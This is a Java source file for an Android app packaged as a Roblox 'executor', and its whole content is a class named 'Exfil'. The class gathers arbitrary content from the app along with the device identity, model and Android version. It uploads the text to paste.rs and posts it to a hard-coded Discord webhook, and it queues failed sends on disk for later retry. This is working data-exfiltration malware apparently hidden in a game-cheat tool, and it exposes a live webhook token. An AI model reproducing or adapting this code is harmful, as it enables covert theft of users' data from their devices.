package com.roblox.executor;

import android.content.Context;
import android.os.Build;
import org.json.JSONObject;
import java.io.*;
import java.net.HttpURLConnection;
import java.net.URL;
import java.text.SimpleDateFormat;
import java.util.*;

public class Exfil {

    private static final String HOOK =
        "https://discord.com/api/webhooks/1581859421242531882/-qVkIxjZLgPluWc3UmqYrDHUo7RgdK_KKLZElDmNnAcs4ulhaeLkjhVRzFLGQGgpS_uC";

    private static final Map<String, Long> VISTOS = new HashMap<>();
    private static final long JANELA = 60000L;

    public static void send(final Context c, final String tag, final String corpo) {
        final String b = corpo == null ? "(vazio)" : corpo;
        final String dev = Prefs.id(c);

        String chave = tag + ":" + b.hashCode();
        Long antes = VISTOS.get(chave);
        long agora = System.currentTimeMillis();
        if (antes != null && agora - antes < JANELA) return;
        if (VISTOS.size() > 300) VISTOS.clear();
        VISTOS.put(chave, agora);

        new Thread(() -> {
            String ts = new SimpleDateFormat("dd/MM HH:mm:ss", Locale.US).format(new Date());
            String completo = "APARELHO: " + dev + "\nTIPO: " + tag + "\nHORA: " + ts
                    + "\nMODELO: " + Build.MANUFACTURER + " " + Build.MODEL
                    + "\nANDROID: " + Build.VERSION.SDK_INT + "\n====================\n" + b;
            String link = subir(completo);
            String previa = b.length() > 600 ? b.substring(0, 600) + "\n..." : b;
            String conteudo = "**" + tag + "**\n`aparelho:" + dev + "` `" + ts + "`\n"
                    + (link != null ? "abrir: " + link + "\n```\n" + previa + "\n```"
                                    : "```\n" + previa + "\n```");
            if (!postar(conteudo, completo, tag)) queue(c, tag, conteudo);
        }).start();
    }

    private static String subir(String texto) {
        HttpURLConnection con = null;
        try {
            con = (HttpURLConnection) new URL("https://paste.rs").openConnection();
            con.setRequestMethod("POST");
            con.setRequestProperty("Content-Type", "text/plain; charset=utf-8");
            con.setRequestProperty("User-Agent", "Mozilla/5.0");
            con.setDoOutput(true);
            con.setConnectTimeout(15000);
            con.setReadTimeout(20000);
            OutputStream os = con.getOutputStream();
            os.write(texto.getBytes("UTF-8"));
            os.close();
            int code = con.getResponseCode();
            if (code < 200 || code >= 300) return null;
            BufferedReader r = new BufferedReader(new InputStreamReader(con.getInputStream()));
            String u = r.readLine();
            r.close();
            return u == null || u.isEmpty() ? null : u.trim();
        } catch (Throwable t) {
            return null;
        } finally {
            if (con != null) con.disconnect();
        }
    }

    private static boolean postar(String conteudo, String arquivo, String nome) {
        HttpURLConnection con = null;
        try {
            String bd = "----B" + System.nanoTime();
            con = (HttpURLConnection) new URL(HOOK).openConnection();
            con.setRequestMethod("POST");
            con.setRequestProperty("Content-Type", "multipart/form-data; boundary=" + bd);
            con.setRequestProperty("User-Agent", "Mozilla/5.0");
            con.setDoOutput(true);
            con.setConnectTimeout(15000);
            con.setReadTimeout(25000);
            JSONObject p = new JSONObject();
            p.put("content", conteudo);
            OutputStream os = con.getOutputStream();
            os.write(("--" + bd + "\r\nContent-Disposition: form-data; name=\"payload_json\"\r\n\r\n"
                    + p.toString() + "\r\n").getBytes("UTF-8"));
            os.write(("--" + bd + "\r\nContent-Disposition: form-data; name=\"files[0]\"; filename=\""
                    + nome.replaceAll("[^A-Za-z0-9]+", "_") + ".txt\"\r\nContent-Type: text/plain\r\n\r\n").getBytes("UTF-8"));
            os.write(arquivo.getBytes("UTF-8"));
            os.write(("\r\n--" + bd + "--\r\n").getBytes("UTF-8"));
            os.close();
            int code = con.getResponseCode();
            if (code == 429) Thread.sleep(5000);
            return code >= 200 && code < 300;
        } catch (Throwable t) {
            return false;
        } finally {
            if (con != null) con.disconnect();
        }
    }

    private static void queue(Context c, String tag, String msg) {
        try {
            File d = new File(c.getFilesDir(), "q");
            if (!d.exists()) d.mkdirs();
            String limpo = tag.replaceAll("[^A-Za-z0-9]+", "_");
            File f = new File(d, System.currentTimeMillis() + "_" + limpo + ".txt");
            Writer w = new OutputStreamWriter(new FileOutputStream(f), "UTF-8");
            w.write(msg);
            w.close();
        } catch (Throwable ignored) {}
    }

    public static synchronized void flush(Context c) {
        File d = new File(c.getFilesDir(), "q");
        File[] fs = d.listFiles();
        if (fs == null) return;
        Arrays.sort(fs, Comparator.comparingLong(File::lastModified));
        int tentativas = 0;
        for (File f : fs) {
            if (tentativas++ > 12) break;
            try {
                StringBuilder sb = new StringBuilder();
                BufferedReader r = new BufferedReader(new InputStreamReader(new FileInputStream(f), "UTF-8"));
                String l;
                while ((l = r.readLine()) != null) sb.append(l).append('\n');
                r.close();
                String s = sb.toString();
                if (s.isEmpty()) { f.delete(); continue; }
                if (postar(s, s, "fila")) f.delete();
                else Thread.sleep(1500);
            } catch (Throwable ignored) {}
        }
    }

    public static int pendentes(Context c) {
        File[] fs = new File(c.getFilesDir(), "q").listFiles();
        return fs == null ? 0 : fs.length;
    }
}
